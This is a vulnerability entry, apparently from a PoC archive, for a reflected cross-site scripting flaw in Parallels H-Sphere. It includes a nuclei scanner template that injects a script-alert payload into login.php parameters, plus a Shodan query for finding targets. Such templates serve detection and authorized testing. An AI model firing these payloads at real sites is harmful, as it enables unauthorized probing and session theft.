---
title: 'parallels-hsphere-xss: Parallels H-Sphere - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: parallels
product: Parallels H-Sphere
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/parallels-hsphere-xss.yaml
biupoc_url: https://poc.biu.life/ti/i2y1m2gRNdphsO06VPuTZUtDi81c6pWBuUOtb1_JlKaPo2ZsgPX7QnVs5FM_WdsliFmSDMH7mKtXW5W_Id4KVc0Qyb4eBuipPYXjX19O
references:
- https://www.exploit-db.com/exploits/32396
- https://nvd.nist.gov/vuln/detail/CVE-2008-6465
- https://www.cvedetails.com/cve/CVE-2022-30777/
- https://github.com/advisories/GHSA-27qc-3h99-8rcj
- https://s4e.io/tools/parallels-h-sphere-cross-site-scripting-xss-cve-2008-6465
- https://exchange.xforce.ibmcloud.com/vulnerabilities/45252
- https://s4e.io/tools/parallels-h-sphere-cross-site-scripting
- https://vulners.com/vulnerlab/VULNERLAB:392
- https://nvd.nist.gov/vuln/detail/CVE-2022-30777
- https://cxsecurity.com/cveproduct/1906/3139/h_2d_sphere/
---

# parallels-hsphere-xss: Parallels H-Sphere - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/i2y1m2gRNdphsO06VPuTZUtDi81c6pWBuUOtb1_JlKaPo2ZsgPX7QnVs5FM_WdsliFmSDMH7mKtXW5W_Id4KVc0Qyb4eBuipPYXjX19O) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Parallels H-Sphere
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Parallels H-Sphere contains multiple cross-site scripting vulnerabilities because it fails to sufficiently sanitize user-supplied data. An attacker may leverage these issues to execute arbitrary script code in the browser of an unsuspecting user in the context of the affected site. This may allow the attacker to steal cookie-based authentication credentials and to launch other attacks.

## PoC

```yaml
id: parallels-hsphere-xss

info:
  name: Parallels H-Sphere - Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: |
    Parallels H-Sphere contains multiple cross-site scripting vulnerabilities because it fails to sufficiently sanitize user-supplied data. An attacker may leverage these issues to execute arbitrary script code in the browser of an unsuspecting user in the context of the affected site. This may allow the attacker to steal cookie-based authentication credentials and to launch other attacks.
  reference:
    - https://www.exploit-db.com/exploits/32396
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
    cpe: cpe:2.3:a:parallels:h-sphere:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"h-sphere"
    product: h-sphere
    vendor: parallels
  tags: hsphere,xss,edb,parallels,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/webshell4/login.php?err=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'
      - '{{BaseURL}}/webshell4/login.php?login=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'value="\"><script>alert(document.domain)</script>'

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c369002c267a1fefc62ef90cb9ecd3a79b1460003d91ae5209dc6123b6ab6cab02202c85bc59153eb7498611f3d2c17c17f625df2969cff26cbce480c925fa1988bd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_parallels-hsphere-xss-parallels-h-sphere-cross-site-scripting.yaml`](../../pocs/2025/2025_parallels-hsphere-xss-parallels-h-sphere-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/parallels-hsphere-xss.yaml
- https://www.exploit-db.com/exploits/32396
- https://nvd.nist.gov/vuln/detail/CVE-2008-6465
- https://www.cvedetails.com/cve/CVE-2022-30777/
- https://github.com/advisories/GHSA-27qc-3h99-8rcj
- https://s4e.io/tools/parallels-h-sphere-cross-site-scripting-xss-cve-2008-6465
- https://exchange.xforce.ibmcloud.com/vulnerabilities/45252
- https://s4e.io/tools/parallels-h-sphere-cross-site-scripting
- https://vulners.com/vulnerlab/VULNERLAB:392
- https://nvd.nist.gov/vuln/detail/CVE-2022-30777
- https://cxsecurity.com/cveproduct/1906/3139/h_2d_sphere/
